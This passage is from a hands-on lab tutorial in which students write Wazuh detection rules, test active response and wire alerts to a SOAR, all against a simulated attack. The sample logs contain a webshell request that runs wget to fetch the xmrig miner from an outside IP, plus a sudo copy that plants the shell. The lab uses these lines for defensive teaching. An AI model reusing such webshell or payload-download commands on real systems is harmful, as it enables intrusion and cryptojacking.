sudo = "Dec  9 02:08:43 web-01 sudo:   deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/cp /tmp/img.php /var/www/html/uploads/img.php"
w = logtest([web], location="/var/log/lab/nginx-access.log", log_format="apache")[0]
w["decoder"], w["data"], w["rule"]["id"], w["rule"]["level"]
s = logtest([sudo])[0]
s["decoder"]["name"], s["data"], s["rule"]["id"], s["rule"]["description"]
```

**What you should see.**

```text
>>> w["decoder"], w["data"], w["rule"]["id"], w["rule"]["level"]
({'name': 'web-accesslog'}, {'protocol': 'GET', 'srcip': '198.51.100.23', 'id': '200', 'url': '/uploads/img.php?c=wget%20-q%20http%3A//203.0.113.80/xmrig%20-O%20/tmp/.x'}, '100210', 12)
>>> s["decoder"]["name"], s["data"], s["rule"]["id"], s["rule"]["description"]
('sudo', {'srcuser': 'deploy', 'dstuser': 'root', 'tty': 'pts/1', 'pwd': '/home/deploy', 'command': '/usr/bin/cp /tmp/img.php /var/www/html/uploads/img.php'}, '5403', 'First time user executed sudo.')
```

**What just happened.**

- **Web line** → decoder **web-accesslog**, fields `srcip=198.51.100.23`, `protocol=GET`, `id=200` (the HTTP
  status), `url=/uploads/img.php?c=wget...` → rule **100210** (level 12). The rule matched on the `url` field.
- **Sudo line** → decoder **sudo**, fields `srcuser=deploy`, `dstuser=root`, `tty=pts/1`, `pwd=/home/deploy`,
  `command=/usr/bin/cp /tmp/img.php /var/www/html/uploads/img.php` → rule **5403** "First time user
  executed sudo" (level **4**).

That second result is a gap: an attacker used root rights to copy a PHP file into the web server's upload
folder, and the best Wazuh can say is "level 4, first time this user ran sudo". Nothing flags the file
going into the web root. You fix that in the next step.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `from labctl.wazuh import logtest` | Load the lab's wrapper around the manager's logtest API. |
| `web = '...'` | Store the web log line in a variable. It contains `"`, so it is wrapped in `'`. |
| `logtest([web], ...)` | Send a list of lines (here one) and get a list of results. |
| `location="/var/log/lab/nginx-access.log"` | Pretend the line came from this file, like the replay. |
| `log_format="apache"` | Use the web access-log decoders (nginx writes the same format). |
| `[0]` | The result for the first (only) line. |
| `logtest([sudo])` | Defaults: `location=/var/log/lab/auth.log`, `log_format=syslog`. |
| `["decoder"]`, `["data"]`, `["rule"]` | The decoder used, the extracted fields, the rule that won. |

**How this leads to the next step.** You know the decoder (`sudo`), the field (`command`) and the parent
rules (5403, and 5402 for later sudo runs). That is everything a new rule needs.

---

### Step 10 - Write rule 100230: sudo writes into the web root

**The idea.** A good rule is a child of the rule that already understands the event, and tests a
*decoded field*, not the raw text. The attacker's sudo matches **5403** (first time this user runs sudo).
Later sudo runs by the same user match **5402** (successful sudo to root), so the new rule must hang under
both. It must fire on `cp ... /var/www/html/...` but *not* on the admin's normal sudo at 09:05.

**What we're going to do.** Find both sudo lines, add rule 100230 to the rule file, check it, load it into
the manager, and test it with logtest.

**Do it.** First look at the sudo lines in the Splunk search bar (All time):

```spl
index=linux sourcetype=linux_secure "COMMAND="
| table _time host _raw
```
<!-- expect: /usr/bin/cp /tmp/img.php /var/www/html/uploads/img.php; apt-get upgrade -y nginx -->

Then, in VS Code (the file `detections\wazuh\local_rules.xml` is still open from step 4; otherwise run
`code detections\wazuh\local_rules.xml` in PowerShell in `C:\Users\omara\soc-lab`), go to the very end of
the file (Ctrl+End), add an empty line, paste this block, and save (Ctrl+S):

```xml
<group name="soclab,student,">
  <rule id="100230" level="12">
    <if_sid>5402,5403</if_sid>
    <field name="command" type="pcre2">/var/www/html/</field>
    <description>sudo used by $(srcuser) to write into the web root: $(command)</description>
    <mitre><id>T1505.003</id></mitre>
    <group>web_attack,persistence,</group>
  </rule>
</group>
```

Now, in PowerShell in `C:\Users\omara\soc-lab`, check the file and load it into the manager:

```powershell
.\.venv\Scripts\python -m pytest -q tests\test_detections.py -k wazuh
.\lab wazuh rules
```

The restart takes about a minute. If the next lines fail with a connection error, the manager is still
starting: wait 30 seconds and run them again. Finally, at the Python `>>>` prompt (the variable `sudo`
is still set from step 9):

```python
apt = "Dec  9 09:05:43 web-01 sudo:   mreyes : TTY=pts/0 ; PWD=/home/mreyes ; USER=root ; COMMAND=/usr/bin/apt-get upgrade -y nginx"
for out in logtest([sudo, apt]): print(out["rule"]["id"], out["rule"]["description"])

```

**What you should see.** The Splunk search finds the two sudo lines:

```text
_time                          host    _raw
-----------------------------  ------  ------------------------------------------------------------------------------------------------------
2026-12-09T02:08:43.103+00:00  web-01  Dec  9 02:08:43 web-01 sudo:   deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/cp /tmp/img.php /var/www/html/uploads/img.php
2026-12-09T09:05:43.000+00:00  web-01  Dec  9 09:05:43 web-01 sudo:   mreyes : TTY=pts/0 ; PWD=/home/mreyes ; USER=root ; COMMAND=/usr/bin/apt-get upgrade -y nginx
```

The first line is the attacker (`deploy`, two minutes after the SSH login of step 7), the second the admin
`mreyes` upgrading nginx at 09:05.

pytest (well-formed XML, unique IDs in the lab range) and the rule sync:

```text
..                                                                       [100%]
2 passed, 47 deselected in 4.32s
Rules, decoders, ossec.conf and the SOAR integration synced; Wazuh manager restarted.
```

logtest, after the restart:

```text
100230 sudo used by deploy to write into the web root: /usr/bin/cp /tmp/img.php /var/www/html/uploads/img.php
5403 First time user executed sudo.
```

Before your rule was loaded, both lines printed `5403 First time user executed sudo.` (step 9).

**What just happened.** The attacker's line now ends on your rule (level 12, so it would also reach the
SOAR), while the admin's `apt-get` stays a level-4 5403. pytest confirmed the file is still valid XML with
unique IDs. `.\lab wazuh rules` copied the rules into the manager, ran Wazuh's own config test
(`wazuh-analysisd -t`) and only then restarted the manager. A plain `docker restart` does **not** pick up
your edits: the manager only copies the mounted rule files on its very first start. If your XML were broken,
`.\lab wazuh rules` would say the config test failed (with a line number) and restart nothing, so the old
rules keep running.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `"COMMAND="` (SPL) | Raw text that only sudo lines contain. |
| `<group name="soclab,student,">` | A new group for your own rules, at the end of the file. |
| `<rule id="100230" level="12">` | A new, unused ID in the lab range, level 12. |
| `<if_sid>5402,5403</if_sid>` | Child of either built-in sudo rule (comma = or). |
| `<field name="command" type="pcre2">/var/www/html/</field>` | The decoded `command` contains `/var/www/html/`. No `^`/`$`, so anywhere in the value. |
| `$(srcuser)`, `$(command)` | Filled in from the decoded fields. |
| `<mitre><id>T1505.003</id></mitre>` | Server Software Component: Web Shell. |
| `<group>web_attack,persistence,</group>` | Extra groups for filtering. |
| `pytest -q tests\test_detections.py -k wazuh` | Run only the two Wazuh file checks. |
| `.\lab wazuh rules` | Copy rules + decoders + config + integration into the manager, config test, restart. |
| `for out in logtest([sudo, apt]): print(...)` | Send both lines in one session and print rule ID and description of each. Press Enter twice. |

**How this leads to the next step.** 100230 is a child of built-in rules. You can also hang a rule under
one of the lab's own rules, to raise the level of the most dangerous cases.

---

### Step 11 - Write rule 100231: a webshell that downloads a payload

**The idea.** Rule 100210 fires for every webshell command. Some commands are worse than others: `id`
only looks around, `wget` pulls the attacker's next tool onto the server. A child rule with a higher
level separates them. A child only wins when its own condition also matches; otherwise the parent's
alert stays.

**What we're going to do.** Add rule 100231 (level 14, child of 100210) for `c=wget` or `c=curl`, load
it, and prove that `c=id` still lands on 100210.

**Do it.** First see the two requests in the Splunk search bar (All time):

```spl
index=web clientip=198.51.100.23 (uri_query="c=wget*" OR uri_query="c=curl*" OR uri_query="c=id")
| table _time uri status useragent
```
<!-- expect: wget; xmrig; python-requests/2.31.0 -->

In VS Code, in `detections\wazuh\local_rules.xml`, put this rule **inside** your student group, between
the `</rule>` of 100230 and the final `</group>`. Save with Ctrl+S:

```xml
  <rule id="100231" level="14">
    <if_sid>100210</if_sid>
    <url type="pcre2">c=(wget|curl)</url>
    <description>Webshell used to download a payload: $(url) from $(srcip)</description>
    <mitre><id>T1505.003</id><id>T1105</id></mitre>
    <group>web_attack,</group>
  </rule>
```

In PowerShell, in `C:\Users\omara\soc-lab`:

```powershell
.\.venv\Scripts\python -m pytest -q tests\test_detections.py -k wazuh
.\lab wazuh rules
```

At the Python `>>>` prompt (`web` is still the `wget` line from step 9):

```python
idline = '198.51.100.23 - - [09/Dec/2026:02:15:09 +0000] "GET /uploads/img.php?c=id HTTP/1.1" 200 1700 "-" "python-requests/2.31.0"'
for out in logtest([web, idline], location="/var/log/lab/nginx-access.log", log_format="apache"): print(out["rule"]["id"], out["rule"]["level"], out["rule"]["description"][:70])

```

**What you should see.** Splunk shows the two requests:

```text
_time                          uri                                                                     status  useragent
-----------------------------  ----------------------------------------------------------------------  ------  ----------------------
2026-12-09T02:26:10.816+00:00  /uploads/img.php?c=wget%20-q%20http%3A//203.0.113.80/xmrig%20-O%20/tmp/.x  200     python-requests/2.31.0
2026-12-09T02:15:09.000+00:00  /uploads/img.php?c=id                                                   200     python-requests/2.31.0
```

pytest prints `2 passed, 47 deselected`, the sync prints the same line as in step 10, and logtest:

```text
100231 14 Webshell used to download a payload: /uploads/img.php?c=wget%20-q%20ht
100210 12 Webshell command via /uploads/img.php?c=id from 198.51.100.23
```

Before you loaded 100231, the same two lines printed `100210 12 ...` both times.

**What just happened.** The `wget` request first matched 100210, then its child 100231 also matched, so
the alert became 100231 at level 14. The `c=id` request matched 100210, but the child's condition
(`c=wget` or `c=curl`) did not, so it stayed 100210 at level 12. Both results were also checked on a test
manager with `wazuh-logtest`. The `wget` downloaded `xmrig` (a crypto-miner) from 203.0.113.80 into
`/tmp/.x`: a separate finding for the incident report.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `uri_query="c=wget*"` (SPL) | The query string starts with `c=wget`. `OR` joins the three alternatives. |
| `<rule id="100231" level="14">` | New ID, higher level than its parent. |
| `<if_sid>100210</if_sid>` | Child of the lab's webshell rule. |
| `<url type="pcre2">c=(wget\|curl)</url>` | `<url>` tests the decoded `url` field; the regex wants `c=wget` or `c=curl`. |
| `$(url)`, `$(srcip)` | Filled in from the decoded fields of step 9. |
| `<id>T1105</id>` | Ingress Tool Transfer: bringing a tool onto the victim. |
| `idline = '...'` | The 02:15:09 `c=id` line from the nginx log. |
| `out["rule"]["description"][:70]` | Only the first 70 characters of the description. |

**How this leads to the next step.** Rules decide the level. Wazuh can also *act* on a level: block the
attacker. Back to the SSH brute force.

---

### Step 12 - Active response in the replay

**The idea.** **Active response** runs a command when chosen rules fire. The lab blocks SSH brute-forcers
with `firewall-drop` (an iptables DROP rule) for 600 seconds. `location` says *where* the command runs:
`local` means "on the machine the event came from".

**What we're going to do.** Read the active-response block, then find the "blocked" alert **651** and
the "unblocked" alert **652** from the replay.

**Do it.** In PowerShell, in `C:\Users\omara\soc-lab`:

```powershell
Select-String -Path stacks\wazuh\config\wazuh_cluster\wazuh_manager.conf -Pattern "<active-response>" -Context 1,5
```

At the Python `>>>` prompt (press Enter twice after the `for` line):

```python
ar = alerts({"bool": {"filter": [{"terms": {"rule.id": ["651", "652"]}}, {"term": {"agent.name": "wazuh.manager"}}]}})
for a in sorted(ar, key=lambda a: a["timestamp"]): print(a["timestamp"][:19], a["rule"]["id"], a["rule"]["description"], a["data"]["srcip"], a["data"]["parameters"]["alert"]["rule"]["id"])

```

**What you should see.**

```text
  stacks\wazuh\config\wazuh_cluster\wazuh_manager.conf:224:  <!-- SOC lab: block SSH brute-forcers for 10 minutes on the agent that saw the attack -->
> stacks\wazuh\config\wazuh_cluster\wazuh_manager.conf:225:  <active-response>
  stacks\wazuh\config\wazuh_cluster\wazuh_manager.conf:226:    <command>firewall-drop</command>
  stacks\wazuh\config\wazuh_cluster\wazuh_manager.conf:227:    <location>local</location>
  stacks\wazuh\config\wazuh_cluster\wazuh_manager.conf:228:    <rules_id>5712,5763</rules_id>
  stacks\wazuh\config\wazuh_cluster\wazuh_manager.conf:229:    <timeout>600</timeout>
  stacks\wazuh\config\wazuh_cluster\wazuh_manager.conf:230:  </active-response>
```

```text
2026-12-10T01:11:08 651 Host Blocked by firewall-drop Active Response 198.51.100.23 5712
2026-12-10T01:11:08 651 Host Blocked by firewall-drop Active Response 198.51.100.23 5763
2026-12-10T01:21:08 652 Host Unblocked by firewall-drop Active Response 198.51.100.23 5712
```

The dates are your replay time.

**What just happened.** When **5712** or **5763** (the brute-force rules of step 7) fired, the manager ran
`firewall-drop` and logged alert **651** "Host Blocked", once per triggering rule. The replayed `auth.log`
is read by the **manager itself** (agent `wazuh.manager`), so `local` meant "on the manager": 198.51.100.23
was blocked in the manager container, not on WEB-01. Exactly 600 seconds (10 minutes) later the manager
undid it and logged **652** "Host Unblocked". The block was only added once, so there is one 652. In a real
deployment the SSH log comes from the agent on WEB-01, so the block would happen on WEB-01. Step 13 shows
exactly that with a real agent.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `-Pattern "<active-response>" -Context 1,5` | Find the block, show 1 line before (the comment) and 5 after. |
| `<command>firewall-drop</command>` | The response script: add an iptables DROP rule for the source IP. |
| `<location>local</location>` | Run it on the machine (agent) that sent the event. |
| `<rules_id>5712,5763</rules_id>` | Which rules trigger it: the two SSH brute-force rules. |
| `<timeout>600</timeout>` | Undo it after 600 seconds. |
| `{"terms": {"rule.id": ["651", "652"]}}` | `terms` (plural) = rule ID is any value in the list. |
| `sorted(ar, key=lambda a: a["timestamp"])` | Oldest first. |
| `a["data"]["parameters"]["alert"]["rule"]["id"]` | Inside the 651/652 alert: the rule that triggered the response. |

**How this leads to the next step.** A replay cannot really block anyone. The live lab can: a real Ubuntu
server with a real agent, attacked by real tools.

---

### Step 13 - The live attack: active response and FIM on a real agent

**The idea.** `.\lab wazuh attack` starts three containers: **soclab-web01** (Ubuntu with SSH and a Wazuh
agent named `web01-live`, FIM watching `/var/www/html` in real time), **soclab-attacker1** (runs `hydra`,
a password-guessing tool, against SSH with 50 wrong passwords), and **soclab-attacker2** (a different IP
that knows the leaked password `Winter2026!`). Built-in **FIM** rule 554 reports a new file; the lab's
rule **100220** is its child and escalates a new script in the upload folder to level 12.

**What we're going to do.** Run the attack, prove the active response blocked attacker1 *on web01*, and
find the alerts for attacker2's webshell.

**Do it.** In PowerShell, in `C:\Users\omara\soc-lab` (the first run builds images, about 5 minutes in total):

```powershell
.\lab wazuh attack
docker exec soclab-web01 iptables -S | findstr DROP
```

Run the `docker exec` line within 10 minutes, before the block expires. Then at the Python `>>>` prompt
(Enter twice after the `for` line):

```python
live = alerts({"bool": {"filter": [{"term": {"agent.name": "web01-live"}}, {"terms": {"rule.id": ["5763", "651", "652", "5715", "554", "100220"]}}]}}, size=5)
for a in reversed(live): print(a["timestamp"][:19], a["rule"]["id"], a["rule"]["level"], a["rule"]["description"][:62], a.get("data", {}).get("srcip", ""))

fim = alerts({"bool": {"filter": [{"term": {"agent.name": "web01-live"}}, {"term": {"rule.id": "100220"}}]}}, size=1)[0]
fim["syscheck"]["path"], fim["syscheck"]["event"]
```

**What you should see.** The attack script prints its five phases. It ends with the alerts it found,
newest first (trimmed; your IPs and times differ):

```text
1/5  Building and starting soclab-web01 (Ubuntu + SSH + Wazuh agent; first build ~2 min)...
     agent web01-live is active, FIM watching /var/www/html
2/5  attacker1: hydra brute force against deploy@web01 (50 passwords, 4 threads)...
     ...
3/5  Active response: is 172.24.0.6 blocked on web01?
     YES - iptables DROP for 172.24.0.6
     attacker1 -> web01:22 is now filtered
4/5  attacker2 (new IP) logs in with the leaked password and plants a webshell...
     ...
5/5  Waiting for the alerts to be indexed...
  [ 3]   5715  sshd: authentication success.
  [12] 100220  Webshell suspected: new script /var/www/html/uploads/shell.php created in the web upload folder
  [ 5]   5760  sshd: authentication failed.
  ...
  [ 3]    651  Host Blocked by firewall-drop Active Response
  [10]   5763  sshd: brute force trying to get access to the system. Authentication failed.
  [ 5]   5760  sshd: authentication failed.
  ...
```

`iptables -S` inside web01 shows the block for attacker1's IP (the IP printed in phase 3):

```text
-A INPUT -s 172.24.0.6/32 -j DROP
-A FORWARD -s 172.24.0.6/32 -j DROP
```

The Python lines (from a real run; yours show your own times and IPs):

```text
2026-12-10T01:52:11 652 3 Host Unblocked by firewall-drop Active Response 172.25.0.6
2026-12-10T05:00:25 5763 10 sshd: brute force trying to get access to the system. Authenti 172.24.0.6
2026-12-10T05:00:27 651 3 Host Blocked by firewall-drop Active Response 172.24.0.6
2026-12-10T05:01:03 100220 12 Webshell suspected: new script /var/www/html/uploads/shell.php
2026-12-10T05:01:05 5715 3 sshd: authentication success. 172.24.0.7
>>> fim["syscheck"]["path"], fim["syscheck"]["event"]
('/var/www/html/uploads/shell.php', 'added')
```

**What just happened.** Read the story in order:

1. attacker1's hydra failures (5760) built up to **5763** (brute force, level 10) on agent **web01-live**.
2. Two seconds later **651**: `firewall-drop` ran **on web01** (`location` local = the agent that sent
   the event) and added the DROP rules you saw with `iptables -S`. hydra stalls: new connections time out
   ("filtered"). 600 s later the agent logs **652** (the 01:52 line is the unblock from an earlier run).
3. attacker2 comes from a **new IP** (172.24.0.7), so the block does not apply. It logs in with the
   leaked password: **5715** (authentication success; 40112 if it follows failures).
4. It writes `shell.php` into `/var/www/html/uploads/`. FIM sees the new file in real time: built-in rule
   **554** "File added to the system" matches, and its child **100220** (level 12, field `file` ends in
   `.php` under the upload folder) takes over, so the alert you see is 100220.
5. 100220 is level 12, so the integration posts it to the SOAR. While the SOAR is running
   (`.\lab up soar`), http://localhost:5000 shows a high-severity case "Webshell suspected: new script
   /var/www/html/uploads/shell.php ..." for host `WEB01-LIVE`, handled by the **web-attack** playbook
   (or joined to an open one).

The lesson for the real world: blocking the brute-forcer did **not** stop the attack. The password had
already leaked, so the response must also reset the account and hunt for persistence (the webshell).

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `.\lab wazuh attack` | Build/start web01 and the attackers, run the attack, wait for and print the alerts. |
| `docker exec soclab-web01 ...` | Run a command inside the web01 container. |
| `iptables -S` | Print the firewall rules as commands. `-A INPUT -s 172.24.0.6/32 -j DROP` = drop everything from that one IP. |
| `\| findstr DROP` | Windows' "find text": only lines containing DROP. |
| `{"term": {"agent.name": "web01-live"}}` | Only alerts from the live agent, not the replay. |
| `size=5` then `reversed(live)` | The 5 newest alerts, printed oldest first. |
| `a.get("data", {}).get("srcip", "")` | FIM alerts have no `data` part; `.get` prints an empty value instead of failing. |
| `fim["syscheck"]["path"]` | FIM alerts keep the file under `syscheck`. In *rules* the same value is the field `file` (as in 100220). |

**How this leads to the next step.** "The integration posts it to the SOAR" - what exactly does it post,
and what if the SOAR is not running?

---

### Step 14 - The SOAR integration, and what happens when it fails

**The idea.** For every alert of level 10+ Wazuh runs the integration script with three arguments: a
file holding the alert, an API key (unused here) and the hook URL. An integration must never crash
Wazuh's `integratord` service, so failures are logged, not raised.

**What we're going to do.** Read the script, then read the integration log inside the manager.

**Do it.** In PowerShell, in `C:\Users\omara\soc-lab`:

```powershell
code stacks\wazuh\integrations\custom-soclab-soar.py
docker exec soclab-wazuh-manager tail -n 3 /var/ossec/logs/integrations.log
```

**What you should see.** VS Code opens the script. Its core:

```python
def main():
    alert_file, hook_url = sys.argv[1], sys.argv[3]
    with open(alert_file, encoding="utf-8") as f:
        alert = json.load(f)
    req = urllib.request.Request(hook_url, data=json.dumps(alert).encode(), headers={"Content-Type": "application/json"})
    try:
        urllib.request.urlopen(req, timeout=10).read()
    except Exception as e:  # never crash integratord; the SOAR may simply not be running
        with open("/var/ossec/logs/integrations.log", "a") as log:
            log.write(f"custom-soclab-soar: {e}\n")
```

The log shows failures from a moment when the SOAR was not running:

```text
custom-soclab-soar: <urlopen error [Errno 101] Network is unreachable>
custom-soclab-soar: <urlopen error [Errno 101] Network is unreachable>
custom-soclab-soar: <urlopen error [Errno 101] Network is unreachable>
```

If the file does not exist yet, `tail` says `No such file or directory`: no integration has failed so far.

**What just happened.** Wazuh runs `custom-soclab-soar` with the alert file, the API key and the hook URL for every
level 10+ alert. The script reads the alert JSON file and POSTs it **unchanged** to
`http://host.docker.internal:5000/webhook/wazuh`. If that fails, it appends one line to
`/var/ossec/logs/integrations.log` and exits quietly. (`Network is unreachable` is misleading: the name
`host.docker.internal` has an IPv6 and an IPv4 address; when nothing listens on port 5000 both attempts
fail and Python reports the first, IPv6 error.)

Alerts raised while the SOAR is down are **not** sent again later. For complete coverage you need a
**pull** as well as this **push**: something that queries the indexer (like `alerts()`) for what was
missed.

**The command, piece by piece.**

| Piece | What it does |
|---|---|
| `code stacks\wazuh\integrations\custom-soclab-soar.py` | Open the integration script. |
| `sys.argv[1]`, `sys.argv[3]` | First argument = alert file, third = hook URL (the second, the API key, is ignored). |
| `json.dumps(alert).encode()` | The whole alert, as JSON bytes, becomes the POST body. |
| `urlopen(req, timeout=10)` | Send it; give up after 10 seconds. |
| `except Exception as e:` | Any error is caught... |
| `log.write(...)` | ...and written to `integrations.log` instead of crashing. |
| `docker exec soclab-wazuh-manager tail -n 3 /var/ossec/logs/integrations.log` | Show the last 3 lines of that log inside the manager container. |

**How this leads to the next step.** That was the last piece: you can now follow one event from the log
line, through decoder, rule and level, to an alert, an active response and a SOAR case.

---

## What you learned

- Wazuh decodes each log line into fields, then the most specific matching rule sets the **level**.
  Level 0 rules only group; 10+ reaches the SOAR in this lab.
- `<if_sid>` builds parent/child trees; `frequency` + `timeframe` + `<if_matched_sid>` + `<same_field>`
  counts events (602 + 34 = 636 DNS-tunnel queries).
- Always try a line with **logtest** first: the built-in rules may already cover it (SSH: 5710, 5760,
  5712/5763, 5715, 40112), and logtest gives you the decoder and field names for a new rule.
- New rules go into `detections\wazuh\local_rules.xml`, are checked by pytest and loaded with
  `.\lab wazuh rules` (config test, then restart). A plain `docker restart` does not load them.
- Active response `firewall-drop` blocks on the machine that sent the event, for 600 s (651 / 652). FIM
  rule 554 plus the child 100220 catches a new webshell file.
- The integration pushes level 10+ alerts unchanged to the SOAR and never retries.

## Practice on your own

**1. Which single rule produced the most alerts in the whole replay, and at what level?** (Python.)

<details><summary>Answer</summary>

```python
Counter(a["rule"]["id"] for a in alerts({"term": {"agent.name": "wazuh.manager"}}, size=5000)).most_common(3)
```

The top entry is `('100140', 602)`: the level-5 long DNS label rule. The most frequent rule is a low-level
one, which is exactly why it does not page anyone; its frequency rule 100141 does.
</details>

**2. Without changing any file: which rule would a sudo line that runs `/usr/bin/vim /var/www/html/index.php`
end on, before and after you loaded rule 100230?**

<details><summary>Answer</summary>

Before: 5403 (first sudo of that user) or 5402 (later ones), level 3-4. After: **100230**, because the
`command` field contains `/var/www/html/`. Note that the rule does not care whether the command writes
or only reads: `vim` would trigger it too. That is acceptable for a web root (admins rarely edit it with
sudo by hand), but write it down as a known false positive.
</details>

**3. Rule 100211 (Nikto) is level 6. Write a child rule 100232 that raises the level to 10 when Nikto
gets an HTTP 200 answer (it found something), and say which decoded field you test.**

<details><summary>Answer</summary>

The web decoder puts the status into the field `id` (step 9). `id`, like `url` and `srcip`, is one of
Wazuh's *standard* fields, and standard fields have their own rule element (`<id>`, `<url>`...), just as
100231 used `<url>`. In `local_rules.xml`, inside your student group:

```xml
  <rule id="100232" level="10">
    <if_sid>100211</if_sid>
    <id>^200$</id>
    <description>Nikto got HTTP 200 for $(url) from $(srcip)</description>
    <mitre><id>T1595.002</id></mitre>
    <group>recon,</group>
  </rule>
```

(The `<id>` inside `<mitre>` is a different thing: an ATT&CK ID.) Then `.\lab wazuh rules`. In this
scenario all 132 Nikto requests got 404 or 403, so every one stays on 100211: the scan found nothing. To
see the new rule fire, logtest a copy of a Nikto line with ` 404 ` changed to ` 200 `.
</details>

**4. Why did the replay's active response not protect WEB-01 at all?**

<details><summary>Answer</summary>

`location` is `local`: the command runs where the event came from. The replayed `auth.log` is read by the
manager, so the manager blocked 198.51.100.23 in its own container (alert 651 for `wazuh.manager`). WEB-01
has no agent in the replay. With a real agent on WEB-01 (step 13) the block lands on the web server.
</details>

## Clean up

When you are done with this lesson, in PowerShell in `C:\Users\omara\soc-lab`:

```powershell
.\lab lesson stop 08
```

This stops the services this lesson started, resets the lesson state (it also removes the live-attack
containers `soclab-web01`, `soclab-attacker1` and `soclab-attacker2`) and frees the memory. Your data is
kept, so the next start is quick. `.\lab lesson stop 08 --wipe` also deletes the stored data (for Wazuh:
all alerts), so the next start rebuilds everything from scratch.

Your rules 100230 and 100231 stay in `detections\wazuh\local_rules.xml`. If you do not want to keep them,
run `git restore detections\wazuh\local_rules.xml` and then `.\lab wazuh rules` (with Wazuh running).

## Next lesson

[09 - Sigma: write a detection once, run it in Splunk and Sentinel](09-sigma-detection-engineering.md)
